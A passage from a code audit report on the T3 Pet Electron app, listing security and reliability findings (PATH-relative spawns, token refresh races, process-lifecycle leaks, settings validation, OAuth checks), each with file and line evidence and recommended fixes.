1. Non-atomic truncating writes during rapid slider drags risk corrupting `settings.json` on crash or shutdown, triggering `.unreadable-*` backup and resetting stored keys/tokens/mutes.
2. Default POSIX permissions (`0o644`) expose `settings.json` (paths, mutes, model configs, encrypted secret blobs) to other local users on shared Unix systems.
3. Stale `memorySecrets`, unrevoked in-memory full-access tokens, and misleading `keysSet` states silently break credential rotation and user visibility.

**Recommended fix:**
Keep `memorySecrets[name]` and `settings.secrets[name]` mutually exclusive; check `getSelectedStorageBackend?.() !== 'basic_text'` on Linux; refuse persistent full-access actions (or revoke on `before-quit`) when OS encryption is unavailable; write `settings.json` atomically (`writeFileSync` temp file with `mode: 0o600` + `fs.renameSync`) inside a `0o700` `USER_DIR`; debounce/use `change` for `#scale`; guard `keys:set` input and trim before emptiness check; reflect decryptability in `keysSet`.

**Notes:**
Corroborated across Tracks 1, 2, 3, and 4. Uncaught `safeStorage.encryptString()` session leaks are tracked under `SEC-03`.

---

### SEC-16: macOS dev LaunchAgent plist permissions, frozen `PATH`, unchecked failures, and `PATH`-relative OS helper spawns

- **Status:** New
- **Severity:** Low
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/platform.js` (`openT3App`, line 28; `setMacDevLoginItem`, lines 50–79; `killTree`, line 85); `src/main.js` (`setLoginItem`, lines 606–612)

**Evidence:**
- `src/platform.js:50-79` & `src/main.js:608`: `setMacDevLoginItem` ignores its boolean return value in `main.js:608` (so `settings.openAtLogin` remains `true` even on failure), writes `~/Library/LaunchAgents/dev.t3pet.desktop.plist` with default umask (`0o644`), freezes the entire current shell `process.env.PATH` into the persistent LaunchAgent (including any transient or relative entries like `.` or `./node_modules/.bin`), and `x()` escapes `& < >` without stripping illegal XML 1.0 control characters (`[\x00-\x08\x0B\x0C\x0E-\x1F]`).
- `src/platform.js:28,85`: `openT3App` spawns bare `'open'` on macOS and `killTree` spawns bare `'taskkill'` on Windows via `PATH` rather than `/usr/bin/open` and `%SystemRoot%\System32\taskkill.exe`.

**Why it is a problem:**
Freezing untrusted/relative `PATH` entries into a persistent login item widens future `PATH`-resolution risk across logins, malformed control characters can break `launchd` XML parsing, and `PATH`-relative helper spawns are susceptible to binary shadowing if a tampered `PATH` is inherited.

**Recommended fix:**
Write the LaunchAgent plist with `mode: 0o600`, strip XML 1.0 control characters, filter relative/unsafe `PATH` segments, reflect `setMacDevLoginItem` failure back to UI/settings, and invoke `/usr/bin/open` and `path.join(process.env.SystemRoot || 'C:\\Windows', 'System32', 'taskkill.exe')` by absolute path.

---

## Reliability & Correctness Findings

### REL-01: `McpSession.post()` clears its 30s `AbortController` timeout before reading `res.text()`, allowing permanent poll deadlock and unbounded memory use

- **Status:** New
- **Severity:** High
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/t3client.js` (`McpSession.post`, lines 43–54); `src/main.js` (`poll`, lines 368–399; `pollNow`, lines 402–408)

**Evidence:**
- `src/t3client.js:43-54`: `clearTimeout(timer)` runs in `finally` immediately after `await fetch(...)` resolves response headers, **before** `const text = await res.text();` on line 54.
- `src/main.js:369,403`: `poll()` immediately returns while `polling === true`, and `pollNow()` ("Check again") loops `while (polling && pollPromise) await pollPromise.catch(() => {});`.

**Why it is a problem:**
Any stalled response body or unclosed `text/event-stream` response hangs `res.text()` indefinitely, permanently setting `polling = true` and freezing all background polling and "Check again" clicks until the user restarts T3 Pet. Stream errors during `res.text()` also escape outside the `try/catch`, and response body size is unbounded.

**Recommended fix:**
Move body reading inside the `try` block guarded by the same `AbortController` so `clearTimeout(timer)` runs only after body completion, and enforce a bounded streaming byte limit (e.g., 4–8 MB) before decoding JSON/SSE.

---

### REL-11: Broken concurrency state (`this.abort`, `this.child`, `blank-canvas.png`) and orphaned paid jobs in `PetBuilder`

- **Status:** New
- **Severity:** High
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/builder.js` (`run`, lines 79, 90; `build`, lines 112, 144–153; `buildWithApi`, lines 282–290; `blankCanvas`, lines 332–341, 366; `http`, lines 374–382)

**Evidence:**
- `src/builder.js:282-290`: Runs up to 3–4 image jobs concurrently via `await Promise.all(ready.slice(i, i + concurrency).map(runJob))`.
- `src/builder.js:374-382`: `this.abort = new AbortController(); const t = setTimeout(() => this.abort.abort(), timeoutMs);` overwrites a single shared instance property across concurrent requests.
- `src/builder.js:79,90`: `this.child = child;` / `this.child = null;` overwrites a single shared child reference across concurrent Python calls (`toPng`, `blankCanvas`).
- `src/builder.js:332-341,366`: `blankCanvas()` checks `if (fs.existsSync(p)) return p;` then spawns Python to write `references/blank-canvas.png` without locking or deduplication.
- `src/builder.js:112,144-153`: When one job rejects in `Promise.all`, sibling in-flight jobs are never aborted, `active` flips to `false`, and starting a new build resets `this.cancelled = false`.

**Why it is a problem:**
1. **Cross-request timeout & broken cancel:** Clicking Cancel aborts only the last-started HTTP call. When Job A's timer fires, `this.abort.abort()` kills Job C's healthy request while leaving Job A stuck.
2. **Venice `blank-canvas.png` race:** In wave 2 (9 pose jobs ready after `base`), 3–4 concurrent Venice jobs all see `!existsSync` and spawn Python simultaneously to write the exact same file—causing `PermissionError` on Windows or allowing a sibling to read a half-written PNG into `dataUrl()`.
3. **Runaway paid API calls & cross-build corruption:** After a single job fails, orphaned sibling jobs keep making paid FAL/Venice requests and mutating `this.state`; starting a second build sets `this.cancelled = false`, un-cancelling Build 1's leaked jobs so they corrupt Build 2's progress, logs, and abort controller.

**Recommended fix:**
Create a per-build `AbortController` and `Set<ChildProcess>` scoped to each build run instead of mutable singleton fields (`this.abort`/`this.child`/`this.cancelled`). Combine per-request timeouts with the build signal via `AbortSignal.any([buildAbort.signal, AbortSignal.timeout(timeoutMs)])`. Deduplicate `blankCanvas()` with a cached per-run Promise and atomic temp-file + `renameSync`. On any batch error, abort `buildAbort` and `await Promise.allSettled(...)` before clearing `active`.

---

### REL-12: Process lifecycle failures: orphaned `codex app-server` trees on Cancel/quit, hung builds, and uncaught Electron main-process crashes

- **Status:** New
- **Severity:** High
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/platform.js` (`killTree`, lines 82–88); `src/codex-appserver.js` (lines 19–24, 36–37, 49, 60–63, 121–125, 141–144); `src/builder.js` (lines 66–72, 89–92); `src/main.js` (app quit lifecycle, line 443)

**Evidence:**
- `src/platform.js:82-88`: On macOS/Linux, `killTree()` sends `child.kill('SIGTERM')` (not process-group kill); on Windows, `spawn('taskkill', ['/pid', String(child.pid), '/T', '/F'])` does not check `child.pid` or `child.signalCode` and attaches no `'error'` event handler.
- `src/codex-appserver.js:19,21,141-144`: Spawns via `{ shell: true }` (so `this.child` is `/bin/sh` on POSIX, with `codex app-server` as a grandchild); `stop()` never calls `failAll()`, relying solely on `child.on('close')`.
- `src/codex-appserver.js:60-63` & `src/builder.js:91-92`: Writes to `child.stdin` without attaching `child.stdin.on('error', ...)`; `builder.js:89` also omits clearing `this.child` on `'error'`.
- `src/codex-appserver.js:121-125`: `const done = this.waitFor(...); await this.request('turn/start', ...); const fin = await done;` creates `done` with no rejection handler attached before `await this.request(...)`.
- `src/codex-appserver.js:36-37,49`: `JSON.parse("null")` returns `null` -> `msg.id` throws uncaught `TypeError` inside the `readline` callback; `this.write(...)` throws uncaught if `this.closed` flips mid-turn.
- `src/main.js:443`: Quitting T3 Pet never calls `builder.cancel()`.

**Why it is a problem:**
1. **Orphaned Codex & permanent UI hang on Cancel (macOS/Linux):** Cancelling kills only `/bin/sh`, leaving `codex app-server` (and any full-access subagents) running in the background burning quota and keeping stdout open, so `'close'` never fires and `runTurn()` hangs for up to 90 minutes with `builder.state.active` stuck `true`.
2. **Orphaned processes on app quit:** Closing T3 Pet during a build leaves Codex/Python running unmanaged.
3. **Uncaught Electron main-process crashes:** Missing `codex`/`python` binaries or early exits trigger unhandled `EPIPE` on `child.stdin`; a failing `turn/start` leaves `done` as an `UnhandledPromiseRejection`; a JSON primitive on stdout or missing `taskkill` on Windows crashes Electron synchronously.

**Recommended fix:**
Spawn without `shell: true` and with `detached: true` on POSIX so `killTree` signals the process group (`process.kill(-child.pid, 'SIGTERM')` with delayed `SIGKILL` fallback); guard `child.pid` and `signalCode`; attach `.on('error', () => {})` to `taskkill` and `child.stdin`; call `this.failAll(new Error('Stopped'))` and close `readline` in `CodexAppServer.stop()`; guard `done` against unhandled rejections (`done.catch(() => {})`), guard `if (!msg || typeof msg !== 'object') return;` and `try/catch` around `this.write` in `onLine`; and call `builder.cancel()` in `app.on('before-quit')`.

**Notes:**
Corroborated independently by Tracks 1 and 4.

---

### REL-02: Concurrent 401 refresh race in `T3Client.call()` / `readCredential()` wipes freshly issued tokens and breaks polling for 60 seconds

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/t3client.js` (`T3Client.readCredential`, lines 179–199; `T3Client.call`, lines 211–234); `src/tasks.js` (`TaskSource.snapshot`, lines 215–234)

**Evidence:**
- `src/tasks.js:215` calls `this.listThreads(link.id, false)` concurrently for all linked environments via `Promise.all(...)`.
- `src/t3client.js:215-224`: On `e.code === 'unauthorized'`, `call()` unconditionally executes `delete this.sessions[kind]; this.saveSecret('read', null); await this.readCredential({ forceNew: true });` without comparing `s.token` against the currently stored credential.
- `readCredential()` (`lines 179-199`) has no single-flight promise, and `this.saveSecret('read', cred)` (line 195) is outside the `try/catch` (lines 187–193).

**Why it is a problem:**
With 2+ linked machines, when a read token expires or is revoked, concurrent in-flight requests all fail with 401. Request 1 issues and saves `Token NEW` and succeeds; Request 2 (which sent `Token OLD`) then receives 401, blindly deletes `Token NEW` from storage without revoking it in T3 (orphaning it), and fails `readCredential({ forceNew: true })` against the 60-second backoff just set by Request 1—causing polling to drop to database-only mode with an auth error for 60 seconds before minting a third token. The same stale-401 wipe affects concurrent `kind === 'actions'` calls.

**Recommended fix:**
Add single-flight deduplication (`this.issuingRead`) to `readCredential()`. In `call()`'s 401 handler, only clear `this.sessions[kind]` / `saveSecret(kind, null)` / re-issue when the current stored token still matches `s.token`; otherwise retry once with the already-refreshed credential.

---

### REL-03: MCP Streamable HTTP / SSE parsing and session-recovery defects in `McpSession`

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/t3client.js` (`McpSession.post`, lines 53–70; `McpSession.init`, lines 72–80; `McpSession.callTool`, lines 82–101)

**Evidence:**
- `src/t3client.js:59-61`: SSE parsing takes only the last single `data:` line (`JSON.parse(datas[datas.length - 1])`) without splitting on SSE event boundaries (`\r?\n\r?\n`), joining multi-line `data:` payloads, or matching JSON-RPC `msg.id === body.id`.
- `src/t3client.js:56,62-69`: HTTP 4xx/5xx on notifications (`body.id === undefined`) is ignored; non-2xx JSON replies lacking `.error` return `undefined` instead of throwing; a valid JSON `null` reply throws an uncaught `TypeError` on `msg.error`.
- `src/t3client.js:72-78`: If `initialize` sets `this.sessionId` and `notifications/initialized` fails, `.catch` resets `this.ready = null` without clearing `this.sessionId`, so the next `initialize` sends a stale `Mcp-Session-Id`.
- `src/t3client.js:87-93`: Concurrent `callTool()` calls catching `e.code === 'session'` unconditionally clear `this.sessionId` and `this.ready`, clobbering each other's in-progress `init()` handshake.
- `src/t3client.js:98`: `OrchestratorMcpFailure` maps server-controlled `data.code` into `McpError.code` in the same namespace as internal transport codes (`'unauthorized'`, `'session'`), allowing a tool error with `code: 'unauthorized'` to wipe stored credentials in `call()` (line 216).

**Why it is a problem:**
Server SSE notifications (`notifications/message`, `notifications/progress`), multi-line SSE frames, keepalive lines, or concurrent session expiry can cause `callTool()` to silently return `undefined` (making T3 Pet think machines have zero threads), misclassify errors, fail session re-initialization, or wipe valid credentials on a tool-level error.

**Recommended fix:**
Parse complete SSE event blocks and select the JSON-RPC response where `msg && typeof msg === 'object' && msg.id === body.id`; explicitly reject non-2xx statuses (mapping 404 to `code: 'session'`); clear `this.sessionId` on `init()` failure and never send `Mcp-Session-Id` on `initialize`; guard session reset in `callTool()` against `this.sessionId === failedSessionId`; and separate tool failure codes (`code: 'tool', toolCode: data.code`) from transport control codes.

---

### REL-04: Unbounded output, incomplete timeout cleanup, and missing token validation in `T3Client.cli()` / `issueSession()`

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/t3client.js` (`T3Client.cli`, lines 149–164; `T3Client.issueSession`, lines 166–171)

**Evidence:**
- `src/t3client.js:158`: On timeout, `child.kill()` is called rather than `killTree(child)` (leaving grandchildren alive under Windows `cmd.exe` and never escalating to `SIGKILL` on POSIX).
- `src/t3client.js:156-160`: `stdout += d; stderr += d;` buffers output with no size limit, and `stdin` defaults to `'pipe'` without closing it.
- `src/t3client.js:168-170`: `issueSession()` echoes up to 200 chars of `r.stdout` on non-zero exit (risking sensitive CLI output leaking into UI error messages) and does not validate `typeof j.token === 'string' && j.token.length > 0` before storing/returning the credential.

**Why it is a problem:**
A hung `t3.cmd` on Windows leaves orphaned processes after timeout; runaway CLI output can exhaust memory; a CLI prompting on stdin stalls for the full 60s timeout; and an unexpected JSON schema from a future T3 update can store `token: undefined` and loop `Authorization: Bearer undefined` failures.

**Recommended fix:**
Use `killTree(child)` with `SIGKILL` escalation on POSIX, pass `stdio: ['ignore', 'pipe', 'pipe']`, cap buffered stdout/stderr (e.g., 2 MB), avoid surfacing `r.stdout` in error messages, and validate `typeof j.token === 'string' && j.token.length > 0` in `issueSession()`.

---

### REL-13: `PetBuilder` HTTP body-read hang, cancel-swallowing paid submission in `falUpload`, missing `img.ok`/status checks, and cost-runaway fallback behavior

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/builder.js` (`build`, lines 132–149, 209; `buildWithApi`, lines 226, 247–266; `http`, lines 374–382; `falUpload`, lines 384–401; `falEdit`, lines 403–434; `veniceEdit`/`veniceGenerate`, lines 436–460)

**Evidence:**
- `src/builder.js:374-382`: `clearTimeout(t)` runs in `finally` as soon as `fetch()` headers arrive, leaving `arrayBuffer()` / `json()` / `text()` reads un-timed and unbounded in memory.
- `src/builder.js:397-400`: `falUpload`'s `catch` swallows `AbortError` when the user clicks Cancel during upload, falls back to inline `dataUrl(file)`, and `falEdit` then invokes `this.http('https://queue.fal.run/...')` (which creates a fresh `AbortController` without checking `this.cancelled`), submitting a **paid** FAL job *after* Cancel was clicked.
- `src/builder.js:423-433`: Polls until the 15-minute deadline if FAL returns `status: 'FAILED'` / `'CANCELLED'` without `sj.error`; calls `await res.json()` before `if (!res.ok)`; omits `if (!img.ok)` and `content-type` validation on image download; and `url.split(',')[1]` throws if no comma exists.
- `src/builder.js:132-149,209,247-266,404,437,450`: Any Codex output formatting mismatch triggers automatic fallback to 10 paid API images; `runJob` retries `retry_prompt_file` and subsequent poses even on terminal `401`/`402`/`403` errors (up to 4 paid calls per pose); a failure on pose 10 discards 9 paid images with no resume; and if a key is cleared mid-build, `getKey()` returns `null` and sends `Authorization: Key null` / `Bearer null`.

**Why it is a problem:**
Causes silent post-cancel billing, multiplied paid API retries on terminal auth/billing failures, 15-minute hangs on stalled responses or failed FAL statuses, and OOM risk on oversized responses.

**Recommended fix:**
Keep timeouts active across bounded streaming body reads (e.g., 50 MB images, 2 MB JSON); rethrow immediately on cancel/`AbortError` in `falUpload`; verify `res.ok` before `.json()` and `img.ok`/image MIME before saving; treat `FAILED`/`CANCELLED` FAL statuses as terminal; stop retrying a provider after `401`/`402`/`403`; fail fast if `!key`; and only auto-fallback from Codex on explicit unavailable/quota outcomes.

---

### REL-19: Missing type/range validation on settings causes 1ms polling spin-loop DoS, `RangeError` crashes, and broken startup

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/main.js` (`loadSettings`, line 76; `focusT3`, line 183; `displayFor`, line 235; `applyPetLayout`, line 265; `poll`, line 388; `startPolling`, line 413; `settings:set`, lines 545–560); `src/tasks.js` (lines 55, 212, 236); `src/watcher.js` (line 93); `src/builder.js` (line 117); `src/renderer/panel.js` (lines 471, 526)

**Evidence:**
- `src/main.js:413`: `setInterval(poll, Math.max(1500, settings.pollMs || 3000))` — if `pollMs` is `NaN`/non-numeric or `> 2147483647` (2³¹−1 ms), Node clamps the interval to **`1 ms`**, spinning `poll()` at up to 1000 Hz. (`remotePollMs = NaN` similarly forces `Date.now() - c.at < NaN` to `false`, polling linked machines every tick.)
- `src/watcher.js:93`: `new Date(Date.now() - lookbackHours * 3600e3).toISOString()` — even through the normal UI `<input type="number" min="1">` (`panel.html:141`), entering a large value (e.g., `1e12`) overflows JS Date and throws `RangeError`, permanently breaking DB fallback until `settings.json` is hand-edited; clearing the input saves `0` (`Number('') === 0`), hiding all DB threads.
- `src/main.js:76,183,235,265,388` & `src/builder.js:117`: Setting `notify: null` crashes `poll()` (`:388`) and Settings (`panel.js:471`); `scale: NaN` crashes `petWin.setBounds()`; non-string `t3App` crashes `fs.existsSync()`; `fallbackOrder: "fal"` spreads into `['f','a','l']` (or throws if non-iterable); corrupted `petPos: {}` or malformed `muted.projects` crashes startup/polling.

**Recommended fix:**
Validate and clamp every field in both `loadSettings()` and `settings:set` (`scale` in `[0.35, 1]`, `pollMs` in `[1500, 300000]`, `remotePollMs` in `[5000, 600000]`, `lookbackHours` in `[1, 8760]`; strict types/enums for `motion`, `dataSource`, `notify`, `fallbackOrder`, `t3App`, `petPos`, `muted`).

**Notes:**
Corroborated across Tracks 1, 3, and 4.

---

### REL-20: Window lifecycle & recovery bugs: infinite crash-respawn loop, dead `panelWin`, premature `unresponsive` kill, pre-ready `second-instance` crash, missing `isDestroyed()` guards

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/main.js` (lines 286–287, 317–345, 469–486, 503–525, 594–602, 632–637)

**Evidence:**
- `src/main.js:286-287,637`: `render-process-gone`, `unresponsive`, and GPU `child-process-gone` schedule `recreatePetWindow()` every 500–800 ms with no backoff, retry cap, deduplication, `'responsive'` cancellation, or `if (app.isQuitting) return;` check.
- `src/main.js:316-345`: `panelWin` has no `render-process-gone` / GPU crash recovery; if its renderer dies, `!panelWin.isDestroyed()` remains `true` and `openPanel()` shows a permanently blank window. Calling `openPanel(tab)` before initial `ready-to-show` shows an unrendered window and drops the `panel:tab` message.
- `src/main.js:474-475`: `resetPet()` calls `recreatePetWindow()` (creating `petWin` with `show: false`) and immediately invokes `setPetVisible(true)` -> `petWin.showInactive()` before `ready-to-show`/`did-finish-load`.
- `src/main.js:632-635`: `second-instance` invokes `setPetVisible` / `openPanel` without awaiting `app.whenReady()`, crashing if a second launch arrives during startup.
- `src/main.js:503,505,517,522,595-601`: `pet:mouse`, `pet:drag`, `pet:menu` (`popup({ window: null })` throws if pet is hidden), `panel:close`, and `builder:pickReference` omit `isDestroyed()`/null guards, and `dialogOpen` is a boolean rather than a counter/re-entrancy lock.

**Recommended fix:**
Guard recovery timers with `app.isQuitting`, deduplicate them with exponential backoff and a circuit breaker, cancel `unresponsive` recovery on `'responsive'`/`closed`, add `render-process-gone` recovery for `panelWin`, wait for `panelReady` before sending `panel:tab`/showing, wrap `second-instance` in `app.whenReady().then(...)`, and guard all IPC handlers with `!win.isDestroyed()`.

---

### REL-21: Renderer/main UI concurrency and resource bugs (`applyConfig` race & base64 slider storm, `renderBuilder` race & hidden errors, `releasePointerCapture` sticky-drag bug, `Notification` GC drop)

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/renderer/pet.js` (lines 79–95, 369–382); `src/renderer/panel.js` (lines 388–399, 442–450, 528, 539); `src/main.js` (lines 137–141, 166, 353–358, 557, 589–592); `src/builder.js` (lines 287–290)

**Evidence:**
- `src/renderer/pet.js:79-95`, `src/renderer/panel.js:528`, `src/main.js:166,557`: Dragging `#scale` fires `settings:set` on every `input` event, synchronously reading and base64-encoding the entire spritesheet over IPC on each tick; `applyConfig` awaits `measureRows()` without a sequence guard, so a stale measurement can overwrite `rowScale` for a newer pet or after `normalizeSize` was disabled.
- `src/renderer/panel.js:442-450` & `src/main.js:589-592`: `renderBuilder` awaits `window.pet.fileUrl(r.contactSheet)` without a generation check (stale completion can overwrite `#bResult` of a newer build). Also, synchronous rejections from `builder.build(req)` (e.g., missing `hatch-pet` skill at `builder.js:109-111`) only call `builder.log(...)` without setting `state.result`, leaving `#bResult` blank and hiding the error inside the collapsed Build log.
- `src/renderer/pet.js:369-382`: `sprite.releasePointerCapture(e.pointerId)` throws `NotFoundError` if capture was already released before `pointerup`, aborting before `override = null; restart(); window.pet.dragEnd();` and leaving the pet stuck in the `sticky: true` running pose without saving its position.
- `src/main.js:353-358`: `new Notification(...)` is not retained in a module-level `Set` until `'close'`/`'failed'`, allowing V8 GC to drop the `'click'` listener before the user clicks the toast (also `title` is uncapped).
- `src/renderer/panel.js:388-399,539`, `src/main.js:137-141`, `src/builder.js:287-290`: Clicking a pet card triggers `loadPets()` twice (`onPets` + `setPet` return), and if `atlas` is not yet loaded, card click handlers are skipped; toggling `[data-notify]` before initial `settings()` resolves throws on `S.notify`; `builder.on('done')` doesn't refresh `tray.setContextMenu(trayMenu())`; and `builder.js:287` freezes the step label at `"Generating images (1/10)"` for all 9 pose jobs.

**Recommended fix:**
Add generation counters to `applyConfig` and `renderBuilder`; debounce `#scale` and avoid re-sending `dataUrl` when only `scale`/`motion` changed; check `sprite.hasPointerCapture(e.pointerId)` before release; retain active `Notification` instances in a `Set` until `'close'`/`'failed'`; set `builder.state.result` on early build errors; refresh `trayMenu()` on `builder.on('done')`; update step text inside `runJob`; and guard `S` / `atlas` initialization in `panel.js`.

---

### REL-22: Codex `CONTACT_SHEET=(\S+)` fails on default macOS/Windows paths with spaces, plus `CodexAppServer` JSON-RPC leaks

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/builder.js` (`buildWithCodex`, lines 174, 208–212); `src/main.js` (lines 23, 25); `src/codex-appserver.js` (lines 23, 48–50, 65–86, 116–125)

**Evidence:**
- `src/builder.js:210-211` & `src/main.js:23,25`: `const csPath = (text.match(/CONTACT_SHEET=(\S+)/) || [])[1] || null;` parses an unquoted non-whitespace token from LLM output. Default Electron `userData` paths contain spaces on both macOS (`~/Library/Application Support/T3 Pet/pet-runs/...`) and Windows (`C:\Users\<user>\AppData\Roaming\T3 Pet\pet-runs\...`), so `\S+` always truncates at `"Application"` / `"T3"` and `fs.existsSync(csPath)` is always `false`. Conversely, `csPath` is never checked for containment inside `runDir`, and lines 174/208 hardcode `CODEX_PETS` instead of `this.petsDir`.
- `src/codex-appserver.js:65-86,116-125`: `request()` has no timeout (hung `initialize`/`thread/start`/`model/list`/`turn/start` stalls builds forever) and leaks `this.pending` if `this.write()` throws; `waitFor()` never calls `clearTimeout()` on resolution or `failAll()` (retaining 5-min and 90-min timers); `this.onEvent = prevOnEvent` is skipped if `turn/start` or `done` rejects; `items.push(msg.params.item)` and `readline` lines are unbounded in memory; and line 49 answers every server-to-client request with `{ decision: 'decline' }` regardless of request schema.

**Recommended fix:**
Locate the contact sheet deterministically inside `runDir` (`path.join(runDir, 'run', 'qa', 'contact-sheet.png')`) with `realpathSync` containment instead of regex-scraping LLM text, and use `this.petsDir`. Add request timeouts, `clearTimeout` cleanup for `pending`/`waiters`, `try/finally` restoration of `this.onEvent`, bounded `items`/line buffering, and proper JSON-RPC error responses for unsupported server requests.

---

### REL-23: Corrupt `pet.json` non-string `displayName` crashes app startup, silent pet overwrite / Windows reserved names in `slug()`, and Python `argparse` leading-dash failures

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/pets.js` (`readPet`, lines 33–34; `listPets`, line 57); `src/main.js` (line 645); `src/builder.js` (`slug`, line 18; `run`, lines 75–94; `buildWithApi`, lines 229–233, 311–319)

**Evidence:**
- `src/pets.js:33-34,57` & `src/main.js:645`: `a.displayName.localeCompare(b.displayName)` throws an uncaught `TypeError` if any pet's `pet.json` has a non-string `displayName` (e.g., number/array/object). Because `listPets()` runs during `app.whenReady()` -> `trayMenu()`, one malformed `pet.json` prevents startup.
- `src/builder.js:18,114,311-319`: `slug()` maps all non-ASCII pet names (e.g., `"ねこ"`, `"いぬ"`) to `'pet'` and silently overwrites `~/.codex/pets/<petId>` with non-atomic writes, and does not reject Windows reserved device names (`con`, `nul`, `aux`, `prn`, `com1`, `lpt1`).
- `src/builder.js:229-233,75-94`: Passing user fields (`req.name`, `req.description`, `req.notes`, `req.style`) as separate argv tokens to Python `argparse` causes any value starting with `-` (e.g., bullet points `- orange fox` in the multiline notes box) to be parsed as CLI flags; non-string fields throw `ERR_INVALID_ARG_TYPE`; `PetBuilder.run()` has no execution timeout and passes full `process.env` to external skill scripts.

**Recommended fix:**
Validate/coerce `id`, `displayName`, `description`, and `spritesheetPath` as bounded strings in `readPet()`. Guard reserved Windows names in `slug()`, disambiguate or confirm before overwriting existing pets, and write `pet.json`/`spritesheet.webp` atomically. Pass `prepare_pet_run.py` flags in `--flag=${value}` equals-form after validating types/allowlists, add per-script timeouts to `PetBuilder.run()`, and pass a minimal allowlisted `env`.

---

### REL-05: OAuth response validation gaps and stale expired-actions status in `enableActions()` and `publicSettings()`

- **Status:** New
- **Severity:** Low
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/t3client.js` (`T3Client.session`, line 202; `T3Client.enableActions`, lines 257, 270–278); `src/main.js` (`publicSettings`, lines 122–128)

**Evidence:**
- `src/t3client.js:257`: `const client = await reg.json();` lacks `.catch(() => ({}))`, throwing raw `SyntaxError` on non-JSON error bodies.
- `src/t3client.js:270-274`: `decj.redirectTo` is not verified to match `redirectUri`'s origin/pathname, `back.searchParams.get('error')` is ignored, and a missing `code` serializes as `"null"` in `URLSearchParams` while still transmitting `code_verifier`.
- `src/t3client.js:278`: `new Date(Date.now() + (tj.expires_in || 0) * 1000).toISOString()` sets `expiresAt` to "now" if `expires_in` is omitted and throws `RangeError` if non-numeric.
- `src/main.js:122,128` & `src/t3client.js:202`: Neither `publicSettings()` nor `session('actions')` checks whether `actions.expiresAt` is in the past, so Settings keeps displaying `"On until <past date>"` until a thread action fails with 401.

**Recommended fix:**
Guard `reg.json()` with `.catch(() => ({}))`, verify `back.origin + back.pathname === redirectUri`, check for `error` and non-empty `code`, validate `Number.isFinite(Number(tj.expires_in)) && Number(tj.expires_in) > 0`, and check `Date.parse(actions.expiresAt) > Date.now()` in `publicSettings()` and `session('actions')`.
